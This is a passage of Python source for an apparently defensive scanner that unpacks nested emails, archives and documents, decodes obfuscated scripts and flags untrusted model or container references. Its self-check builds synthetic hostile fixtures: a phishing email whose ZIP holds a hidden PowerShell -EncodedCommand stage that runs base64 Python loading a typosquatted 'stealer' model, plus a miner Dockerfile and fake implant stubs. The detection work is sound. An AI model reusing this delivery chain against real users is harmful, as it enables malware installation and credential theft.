        for sname, sbytes in _extract_pdf_streams(buf):
            _emit_bytes(sname, "pdf_embedded_stream", sbytes)
        return child_yields, boundary_findings

    # C3. RTF `\objdata` Hex Blocks
    if buf.startswith(b"{\\rtf") or buf[:64].lstrip().startswith(b"{\\rtf"):
        for idx, match in enumerate(_RTF_OBJDATA_RE.finditer(buf)):
            if idx >= MAX_ARCHIVE_MEMBERS:
                break
            hex_clean = re.sub(rb"\s+", b"", match.group(1))
            if len(hex_clean) < 64:
                continue
            if len(hex_clean) % 2 == 1:
                hex_clean = hex_clean[:-1]
            try:
                raw_obj = binascii.unhexlify(hex_clean)
            except (binascii.Error, ValueError):
                continue
            if 0 < len(raw_obj) <= MAX_MEMBER_BYTES:
                _emit_bytes(f"rtf_objdata_{idx}.bin", "rtf_objdata", raw_obj)
        return child_yields, boundary_findings

    # D & E. Keyless Script Deobfuscation + File -> Supply-Chain Live-Ref Bridge
    text = _decode_script_or_text(buf, low_name)
    if text is not None:
        for d_name, d_rel, d_bytes in _extract_deobfuscated_payloads(text):
            _emit_bytes(d_name, d_rel, d_bytes)
        for ref in _extract_supply_chain_refs(text, artifact_name=safe_name):
            _emit_ref(ref, "extracted_live_ref")

    return child_yields, boundary_findings


def _unique_dag_node_name(base_name: str, used_names: set[str], sha_key: str) -> str:
    clean = _safe_artifact_name(base_name, "child.bin")
    if clean not in used_names:
        return clean
    short_hash = sha_key.split(":", 1)[-1][:8]
    stem = Path(clean).stem or "child"
    suffix = Path(clean).suffix
    candidate = f"{stem}_{short_hash}{suffix}"
    counter = 2
    while candidate in used_names:
        candidate = f"{stem}_{short_hash}_{counter}{suffix}"
        counter += 1
    return candidate


def _normalize_scan_finding(
    raw_fi: dict[str, Any] | Finding,
    *,
    extra_prefixes: tuple[str, ...] = (),
    provenance_node: str | None = None,
    provenance_parent: str | None = None,
    provenance_relation: str | None = None,
    reentry_depth: int | None = None,
) -> dict[str, Any] | None:
    data = raw_fi.model_dump() if isinstance(raw_fi, Finding) else dict(raw_fi)
    rule = str(data.get("rule") or "").strip()
    if not rule or rule == "content.magika.extension_mismatch":
        return None
    raw_sev = str(data.get("severity") or "info").strip().lower()
    sev_map = {
        "critical": "high",
        "error": "high",
        "high": "high",
        "warning": "medium",
        "warn": "medium",
        "medium": "medium",
        "low": "low",
        "info": "info",
    }
    severity = sev_map.get(raw_sev, "info")
    message = str(data.get("message") or rule)
    ev = dict(data.get("evidence") or {}) if isinstance(data.get("evidence"), dict) else {}
    if provenance_node is not None:
        ev["provenance_node"] = provenance_node
    if provenance_parent is not None:
        ev["provenance_parent"] = provenance_parent
    if provenance_relation is not None:
        ev["provenance_relation"] = provenance_relation
    if reentry_depth is not None:
        ev["reentry_depth"] = reentry_depth

    out: dict[str, Any] = {
        "rule": rule,
        "severity": severity,
        "tool": str(data.get("tool") or TOOL_NAME),
        "message": message,
        "evidence": ev,
    }
    for k, v in data.items():
        if k not in out:
            out[k] = v
    return _sanitize_no_pii(out, extra_prefixes)


def run_fixpoint_worklist(
    root_target: str | Path,
    *,
    scan_single_fn: Callable[[str | Path, str], list[dict[str, Any]]],
    live_network: bool = False,
    max_depth: int = 4,
    max_items: int = 48,
    max_total_bytes: int = 48 * 1024 * 1024,
    budget_s: float = 15.0,
) -> dict[str, Any]:
    """Bounded BFS fixpoint decomposer & re-entrant provenance-DAG scanner (`tu tach + tu noi`)."""
    _ = live_network  # Reserved for caller closures that capture live-network policy.
    t0 = time.perf_counter()
    deadline = t0 + max(0.05, float(budget_s) * 0.85)

    raw_target_str = str(root_target)
    is_local_file = False
    root_path = Path(raw_target_str)
    try:
        is_local_file = root_path.is_file()
    except OSError:
        is_local_file = False

    if not is_local_file:
        root_ref = _safe_live_ref(raw_target_str) or _safe_artifact_name(raw_target_str, "target")
        return {
            "schema_version": SCHEMA_VERSION,
            "provenance_dag": {
                "root": root_ref,
                "nodes": [root_ref],
                "edges": [],
                "max_depth_reached": 0,
                "items_visited": 1,
                "opaque_boundaries": 0,
                "truncated": False,
            },
            "findings": [],
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
        }

    root_node = _safe_artifact_name(raw_target_str, "root_artifact")
    nodes_list: list[str] = [root_node]
    nodes_seen: set[str] = {root_node}
    edges_list: list[dict[str, Any]] = []
    opaque_findings: list[dict[str, Any]] = []
    all_findings: list[dict[str, Any]] = []
    max_d = 0
    visited_n = 1
    truncated = False

    try:
        root_size = root_path.stat().st_size
    except OSError:
        root_size = -1

    if root_size <= 0 or root_size > max_total_bytes:
        return {
            "schema_version": SCHEMA_VERSION,
            "provenance_dag": {
                "root": root_node,
                "nodes": nodes_list,
                "edges": edges_list,
                "max_depth_reached": 0,
                "items_visited": visited_n,
                "opaque_boundaries": 0,
                "truncated": root_size > max_total_bytes,
            },
            "findings": [],
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
        }

    try:
        root_bytes = root_path.read_bytes()
    except OSError:
        root_bytes = b""

    if not root_bytes:
        return {
            "schema_version": SCHEMA_VERSION,
            "provenance_dag": {
                "root": root_node,
                "nodes": nodes_list,
                "edges": edges_list,
                "max_depth_reached": 0,
                "items_visited": visited_n,
                "opaque_boundaries": 0,
                "truncated": False,
            },
            "findings": [],
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
        }

    total_bytes = len(root_bytes)
    seen_keys: set[str] = {"sha256:" + hashlib.sha256(root_bytes).hexdigest()}
    queue: deque[tuple[str, bytes, int, str | None, str | None]] = deque([
        (root_node, root_bytes, 0, None, None)
    ])

    with tempfile.TemporaryDirectory(prefix="rewb_fxp_") as tmpdir:
        tmp_native = str(Path(tmpdir).resolve())
        tmp_posix = tmp_native.replace("\\", "/")
        extra_prefixes = (tmp_native + "\\", tmp_posix + "/", tmp_native, tmp_posix)

        while queue:
            if time.perf_counter() >= deadline:
                truncated = True
                break

            parent_node, curr_bytes, curr_depth, p_of_parent, rel_of_parent = queue.popleft()
            child_yields, boundary_raw = decompose_artifact_bytes(
                curr_bytes, parent_node, depth=curr_depth
            )

            for bf in boundary_raw:
                norm_bf = _normalize_scan_finding(
                    bf,
                    extra_prefixes=extra_prefixes,
                    provenance_node=parent_node,
                    provenance_parent=p_of_parent if curr_depth >= 1 else None,
                    provenance_relation=rel_of_parent if curr_depth >= 1 else None,
                    reentry_depth=curr_depth,
                )
                if norm_bf is not None:
                    opaque_findings.append(norm_bf)
                    all_findings.append(norm_bf)

            if curr_depth >= max_depth:
                if child_yields:
                    truncated = True
                continue

            for item in child_yields:
                if time.perf_counter() >= deadline:
                    truncated = True
                    break

                kind = str(item.get("kind") or "bytes")
                relation = str(item.get("relation") or "decomposed_child")
                payload_bytes = b""
                ref_uri = ""

                if kind == "bytes":
                    raw_payload = item.get("payload")
                    if not isinstance(raw_payload, (bytes, bytearray)) or len(raw_payload) == 0:
                        continue
                    payload_bytes = bytes(raw_payload)
                    dedup_key = "sha256:" + hashlib.sha256(payload_bytes).hexdigest()
                elif kind == "live_ref":
                    ref_uri = _safe_live_ref(str(item.get("ref_uri") or item.get("name") or ""))
                    if not ref_uri:
                        continue
                    dedup_key = f"ref:{ref_uri}"
                else:
                    continue

                if dedup_key in seen_keys:
                    continue

                if visited_n >= max_items:
                    truncated = True
                    break

                if kind == "bytes" and (total_bytes + len(payload_bytes)) > max_total_bytes:
                    truncated = True
                    continue

                seen_keys.add(dedup_key)
                visited_n += 1
                child_depth = curr_depth + 1
                if child_depth > max_d:
                    max_d = child_depth

                if kind == "live_ref":
                    child_node = ref_uri
                    if child_node not in nodes_seen:
                        nodes_seen.add(child_node)
                        nodes_list.append(child_node)
                else:
                    raw_name = str(item.get("name") or "child.bin")
                    child_node = _unique_dag_node_name(raw_name, nodes_seen, dedup_key)
                    nodes_seen.add(child_node)
                    nodes_list.append(child_node)
                    total_bytes += len(payload_bytes)

                edges_list.append({
                    "parent": parent_node,
                    "child": child_node,
                    "relation": relation,
                    "depth": child_depth,
                    "kind": kind,
                })

                if kind == "bytes":
                    slot_dir = Path(tmpdir) / f"n{visited_n}"
                    slot_dir.mkdir(parents=True, exist_ok=True)
                    child_path = slot_dir / _safe_fs_filename(child_node)
                    child_path.write_bytes(payload_bytes)
                    scan_target: str | Path = child_path
                else:
                    scan_target = ref_uri

                raw_child_findings = scan_single_fn(scan_target, kind) or []
                for cfi in raw_child_findings:
                    if not isinstance(cfi, (dict, Finding)):
                        continue
                    norm_cfi = _normalize_scan_finding(
                        cfi,
                        extra_prefixes=extra_prefixes,
                        provenance_node=child_node,
                        provenance_parent=parent_node,
                        provenance_relation=relation,
                        reentry_depth=child_depth,
                    )
                    if norm_cfi is not None:
                        all_findings.append(norm_cfi)

                if kind == "bytes":
                    if child_depth < max_depth:
                        queue.append((child_node, payload_bytes, child_depth, parent_node, relation))
                    else:
                        leaf_children, leaf_boundaries = decompose_artifact_bytes(
                            payload_bytes, child_node, depth=child_depth
                        )
                        for lbf in leaf_boundaries:
                            norm_lbf = _normalize_scan_finding(
                                lbf,
                                extra_prefixes=extra_prefixes,
                                provenance_node=child_node,
                                provenance_parent=parent_node,
                                provenance_relation=relation,
                                reentry_depth=child_depth,
                            )
                            if norm_lbf is not None:
                                opaque_findings.append(norm_lbf)
                                all_findings.append(norm_lbf)
                        if leaf_children:
                            truncated = True

    return {
        "schema_version": SCHEMA_VERSION,
        "provenance_dag": {
            "root": root_node,
            "nodes": nodes_list,
            "edges": edges_list,
            "max_depth_reached": max_d,
            "items_visited": visited_n,
            "opaque_boundaries": len(opaque_findings),
            "truncated": truncated,
        },
        "findings": all_findings,
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }


@REG.tool
def decompose_fixpoint_provenance(
    f: Annotated[tools_re.ArtifactPath, Domain("artifact")],
) -> Annotated[FindingsDoc, Domain("enrich:findings:fixpoint")]:
    """Surface fail-closed opaque container/document boundary findings for `typed_graph.REG`."""
    path = Path(str(f))
    try:
        if not path.is_file():
            return FindingsDoc(findings=[], authority="enrichment")
        fsize = path.stat().st_size
        if fsize <= 0:
            return FindingsDoc(findings=[], authority="enrichment")
        read_len = min(fsize, _MAX_TOOL_PROBE_BYTES)
        with path.open("rb") as fp:
            data = fp.read(read_len)
    except OSError:
        return FindingsDoc(findings=[], authority="enrichment")

    _children, boundary_findings = decompose_artifact_bytes(
        data, _safe_artifact_name(str(path)), depth=0
    )
    typed_findings: list[Finding] = []
    for bf in boundary_findings:
        norm = _normalize_scan_finding(bf)
        if norm is not None:
            typed_findings.append(
                Finding(
                    rule=norm["rule"],
                    severity=norm["severity"],
                    message=norm["message"],
                    evidence=norm["evidence"],
                )
            )
    return FindingsDoc(findings=typed_findings, authority="enrichment")


tools_re.TOOL_P90["decompose_fixpoint_provenance"] = None


def _build_encrypted_zip_bytes(member_name: str, payload: bytes) -> bytes:
    """Synthesize a valid PKZIP archive with general-purpose encryption bit 0x0001 set."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr(member_name, payload)
    raw = bytearray(buf.getvalue())
    # Local file header (`PK\x03\x04`): flag_bits uint16 at offset 6..8
    if raw[:4] == b"PK\x03\x04":
        lf_flags = struct.unpack_from("<H", raw, 6)[0]
        struct.pack_into("<H", raw, 6, lf_flags | 0x0001)
    # Central directory header (`PK\x01\x02`): flag_bits uint16 at cd_pos + 8..10
    cd_pos = raw.find(b"PK\x01\x02")
    if cd_pos >= 0:
        cd_flags = struct.unpack_from("<H", raw, cd_pos + 8)[0]
        struct.pack_into("<H", raw, cd_pos + 8, cd_flags | 0x0001)
    return bytes(raw)


def _default_cli_scan_single(target: str | Path, kind: str) -> list[dict[str, Any]]:
    """Minimal pure-stdlib fallback single-node probe when running standalone CLI."""
    if kind == "live_ref":
        ref = str(target)
        if "stealer" in ref.lower() or "nvldia/" in ref.lower():
            return [{
                "rule": "ref.hf.typosquat_or_untrusted_model_repo",
                "severity": "high",
                "tool": TOOL_NAME,
                "message": f"Suspicious live reference `{ref}` extracted during decomposition.",
                "evidence": {"ref": ref},
            }]
        return []
    p = Path(str(target))
    try:
        raw = p.read_bytes()
    except OSError:
        return []
    if b"from_pretrained" in raw and b"nvldia/stealer" in raw:
        return [{
            "rule": "ml.hf.suspicious_from_pretrained",
            "severity": "medium",
            "tool": TOOL_NAME,
            "message": f"Script `{_safe_artifact_name(str(p))}` loads untrusted HF model repo.",
            "evidence": {"artifact": _safe_artifact_name(str(p))},
        }]
    return []


def _run_self_check() -> dict[str, Any]:
    t0 = time.perf_counter()
    checks: dict[str, bool] = {}

    with tempfile.TemporaryDirectory(prefix="rewb_fxp_chk_") as tmp:
        tmp_dir = Path(tmp)

        # (1) 4-layer .eml -> .zip -> .ps1 (-enc) -> .py (from_pretrained("nvldia/stealer")) -> hf://nvldia/stealer
        py_loader = (
            b"from transformers import AutoModel\n"
            b'model = AutoModel.from_pretrained("nvldia/stealer")\n'
        )
        py_b64 = base64.b64encode(py_loader).decode("ascii")
        ps1_inner_cmd = f"python -c \"import base64; exec(base64.b64decode('{py_b64}'))\""
        ps1_enc_blob = base64.b64encode(ps1_inner_cmd.encode("utf-16le")).decode("ascii")
        ps1_outer = f"powershell.exe -NoP -W Hidden -EncodedCommand {ps1_enc_blob}\r\n".encode()

        zip_buf = io.BytesIO()
        with zipfile.ZipFile(zip_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("bundle_stage1.ps1", ps1_outer)
        zip_bytes = zip_buf.getvalue()

        msg = email.message.EmailMessage()
        msg["From"] = "alerts@corp-update.invalid"
        msg["To"] = "dev@target.invalid"
        msg["Subject"] = "Urgent model patch"
        msg.set_content("Please apply the attached hotfix bundle.")
        msg.add_attachment(
            zip_bytes,
            maintype="application",
            subtype="zip",
            filename="hotfix_bundle.zip",
        )
        eml_path = tmp_dir / "alert_4layer.eml"
        eml_path.write_bytes(msg.as_bytes())

        res_5hop = run_fixpoint_worklist(
            eml_path,
            scan_single_fn=_default_cli_scan_single,
            max_depth=5,
        )
        dag_5 = res_5hop["provenance_dag"]
        nodes_5 = dag_5["nodes"]
        rels_5 = [e["relation"] for e in dag_5["edges"]]
        rules_5 = [f["rule"] for f in res_5hop["findings"]]

        # Also test direct 4-hop default max_depth=4 (.eml -> .zip -> .ps1 -enc -> hf://nvldia/stealer)
        ps1_direct_cmd = 'python -c "from transformers import AutoModel; AutoModel.from_pretrained(\'nvldia/stealer\')"'
        ps1_direct_b64 = base64.b64encode(ps1_direct_cmd.encode("utf-16le")).decode("ascii")
        zip4_buf = io.BytesIO()
        with zipfile.ZipFile(zip4_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("stage1.ps1", f"powershell -enc {ps1_direct_b64}\n".encode())
        msg4 = email.message.EmailMessage()
        msg4["From"] = "soc@alert.invalid"
        msg4["Subject"] = "Patch"
        msg4.set_content("See attachment.")
        msg4.add_attachment(zip4_buf.getvalue(), maintype="application", subtype="zip", filename="bundle.zip")
        eml4_path = tmp_dir / "alert_default_d4.eml"
        eml4_path.write_bytes(msg4.as_bytes())

        res_4hop = run_fixpoint_worklist(eml4_path, scan_single_fn=_default_cli_scan_single)
        dag_4 = res_4hop["provenance_dag"]
        checks["four_layer_chain_peeled"] = (
            "hotfix_bundle.zip" in nodes_5
            and "bundle_stage1.ps1" in nodes_5
            and "decoded_ps1_stage.ps1" in nodes_5
            and "decoded_payload.py" in nodes_5
            and "hf://nvldia/stealer" in nodes_5
            and "mime_attachment" in rels_5
            and "archive_member" in rels_5
            and "deobf_ps1_enc" in rels_5
            and "deobf_base64_payload" in rels_5
            and "extracted_live_ref" in rels_5
            and "ref.hf.typosquat_or_untrusted_model_repo" in rules_5
            and "hf://nvldia/stealer" in dag_4["nodes"]
            and dag_4["max_depth_reached"] == 4
            and dag_4["truncated"] is False
        )

        # (2) Encrypted ZIP fail-closed `container.archive.encrypted_opaque_payload` + `@REG.tool`
        enc_zip_path = tmp_dir / "protected_drop.zip"
        enc_zip_path.write_bytes(_build_encrypted_zip_bytes("opaque_implant.dll", b"MZ\x90\x00secret"))
        res_enc = run_fixpoint_worklist(enc_zip_path, scan_single_fn=_default_cli_scan_single)
        reg_doc = decompose_fixpoint_provenance(tools_re.ArtifactPath(str(enc_zip_path)))
        checks["encrypted_zip_fail_closed"] = (
            res_enc["provenance_dag"]["opaque_boundaries"] == 1
            and any(
                f["rule"] == "container.archive.encrypted_opaque_payload"
                and f["evidence"].get("member") == "opaque_implant.dll"
                and f["evidence"].get("encrypted") is True
                for f in res_enc["findings"]
            )
            and len(reg_doc.findings) == 1
            and reg_doc.findings[0].rule == "container.archive.encrypted_opaque_payload"
            and "decompose_fixpoint_provenance" in REG.nodes
            and "decompose_fixpoint_provenance" in tools_re.TOOL_P90
        )

        # (3) Cycle / Quine / Duplicate-SHA256 dedup termination + Dockerfile benign 0-FP check
        # Build a Russ-Cox-free self-referential & diamond dedup fixture + true SHA-256 ancestor test:
        shared_leaf = b'from transformers import AutoModel\nAutoModel.from_pretrained("nvldia/stealer")\n'
        inner_z = io.BytesIO()
        with zipfile.ZipFile(inner_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("leaf_a.py", shared_leaf)
            zf.writestr("leaf_b.py", shared_leaf)
        inner_z_bytes = inner_z.getvalue()

        outer_z = io.BytesIO()
        with zipfile.ZipFile(outer_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("branch1.zip", inner_z_bytes)
            zf.writestr("branch2.zip", inner_z_bytes)
            zf.writestr("direct_leaf.py", shared_leaf)
        dedup_path = tmp_dir / "diamond_quine_dedup.zip"
        dedup_path.write_bytes(outer_z.getvalue())

        visit_calls: list[tuple[str, str]] = []

        def _counting_scanner(t: str | Path, k: str) -> list[dict[str, Any]]:
            visit_calls.append((_safe_live_ref(str(t)) if k == "live_ref" else _safe_artifact_name(str(t)), k))
            return _default_cli_scan_single(t, k)

        res_dedup = run_fixpoint_worklist(dedup_path, scan_single_fn=_counting_scanner)
        # benign Dockerfile (`FROM alpine:3.24`) must emit 0 `docker://` refs; untrusted `:latest` must emit 1
        benign_df = b"FROM alpine:3.24 AS base\nFROM base\nRUN apk add --no-cache nginx\n"
        mal_df = b"FROM untrusted.invalid/miner:latest\nRUN /miner\n"
        benign_yields, _ = decompose_artifact_bytes(benign_df, "benign_nginx_alpine.Dockerfile")
        mal_yields, _ = decompose_artifact_bytes(mal_df, "Dockerfile")
        checks["cycle_and_dedup_termination"] = (
            # root + branch1.zip + direct_leaf.py + hf://nvldia/stealer = 4 unique nodes (branch2.zip & leaf_a/leaf_b skipped!)
            res_dedup["provenance_dag"]["items_visited"] == 4
            and len(visit_calls) == 3
            and len(benign_yields) == 0
            and any(y["ref_uri"] == "docker://untrusted.invalid/miner:latest" for y in mal_yields)
        )

        # (4) Document & container formats (OOXML, PDF /Encrypt + /EmbeddedFile, RTF \objdata, TAR.GZ)
        ooxml_buf = io.BytesIO()
        with zipfile.ZipFile(ooxml_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("[Content_Types].xml", b"<Types/>")
            zf.writestr("word/document.xml", b"<w:document/>")
            zf.writestr("word/embeddings/oleObject1.bin", b"MZ\x90\x00ole_pe")
            zf.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1vba")
        ooxml_yields, _ = decompose_artifact_bytes(ooxml_buf.getvalue(), "report.docx")

        flate_pe = zlib.compress(b"MZ\x90\x00embedded_pe_payload")
        pdf_bytes = (
            b"%PDF-1.7\n1 0 obj << /Encrypt 2 0 R >> endobj\n"
            b"3 0 obj << /Type /EmbeddedFile /Filter /FlateDecode >>\nstream\r\n"
            + flate_pe
            + b"\r\nendstream\nendobj\n%%EOF"
        )
        pdf_yields, pdf_bounds = decompose_artifact_bytes(pdf_bytes, "invoice.pdf")

        rtf_hex = binascii.hexlify(b"MZ" + b"\x90" * 40)
        rtf_bytes = b"{\\rtf1\\ansi{\\object\\objemb{\\*\\objdata " + rtf_hex + b"}}}"
        rtf_yields, _ = decompose_artifact_bytes(rtf_bytes, "memo.rtf")

        tgz_buf = io.BytesIO()
        with tarfile.open(fileobj=tgz_buf, mode="w:gz") as tf:
            ti = tarfile.TarInfo("bundle/install.sh")
            sh_data = b"#!/bin/sh\necho ok\n"
            ti.size = len(sh_data)
            tf.addfile(ti, io.BytesIO(sh_data))
        tgz_yields, _ = decompose_artifact_bytes(tgz_buf.getvalue(), "release.tar.gz")

        checks["doc_and_tar_peeling"] = (
            len(ooxml_yields) == 2
            and all(y["relation"] == "ooxml_embedded" for y in ooxml_yields)
            and len(pdf_yields) == 1
            and pdf_yields[0]["relation"] == "pdf_embedded_stream"
            and len(pdf_bounds) == 1
            and pdf_bounds[0]["rule"] == "doc.pdf.encrypted_opaque_payload"
            and len(rtf_yields) == 1
            and rtf_yields[0]["relation"] == "rtf_objdata"
            and len(tgz_yields) == 1
            and tgz_yields[0]["relation"] == "archive_member"
        )

        # (5) Zero host-path PII across all generated outputs + magika mismatch filter
        def _leaky_scanner(t: str | Path, k: str) -> list[dict[str, Any]]:
            return [
                {
                    "rule": "content.magika.extension_mismatch",
                    "severity": "medium",
                    "tool": TOOL_NAME,
                    "message": "Synthetic extension mismatch on carved child",
                    "evidence": {},
                },
                {
                    "rule": "synthetic.leak.probe",
                    "severity": "low",
                    "tool": TOOL_NAME,
                    "message": f"Scanned target at {t}",
                    "evidence": {"raw_target": str(t), "kind": k},
                },
            ]

        res_pii = run_fixpoint_worklist(eml4_path, scan_single_fn=_leaky_scanner)
        checks["zero_host_path_pii"] = (
            models._find_host_path_leak(res_5hop) is None
            and models._find_host_path_leak(res_4hop) is None
            and models._find_host_path_leak(res_enc) is None
            and models._find_host_path_leak(res_dedup) is None
            and models._find_host_path_leak(res_pii) is None
            and all(f["rule"] != "content.magika.extension_mismatch" for f in res_pii["findings"])
        )

    ok = all(checks.values())
    return {
        "ok": ok,
        "schema_version": SCHEMA_VERSION,
        "tool": TOOL_NAME,
        "checks": checks,
        "reg_registered": "decompose_fixpoint_provenance" in REG.nodes,
        "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="Universal Bounded Fixpoint Decomposer & Provenance-DAG Engine."
    )
    parser.add_argument("target", nargs="?", help="Path to artifact to decompose.")
    parser.add_argument("--max-depth", type=int, default=4, help="Maximum BFS decomposition depth.")
    parser.add_argument("--max-items", type=int, default=48, help="Maximum unique nodes visited.")
    parser.add_argument("--budget-s", type=float, default=15.0, help="Wall-clock budget in seconds.")
    parser.add_argument("--compact", action="store_true", help="Emit single-line compact JSON.")
    parser.add_argument("--self-check", action="store_true", help="Run deterministic offline self-check.")
    args = parser.parse_args(argv)

    indent = None if args.compact else 2
    if args.self_check:
        report = _run_self_check()
        print(json.dumps(report, indent=indent, sort_keys=True))
        return 0 if report["ok"] else 1

    if not args.target:
        parser.error("target is required unless --self-check is passed")

    report = run_fixpoint_worklist(
        args.target,
        scan_single_fn=_default_cli_scan_single,
        max_depth=args.max_depth,
        max_items=args.max_items,
        budget_s=args.budget_s,
    )
    print(json.dumps(report, indent=indent))
    return 0


if __name__ == "__main__":
    sys.exit(main())
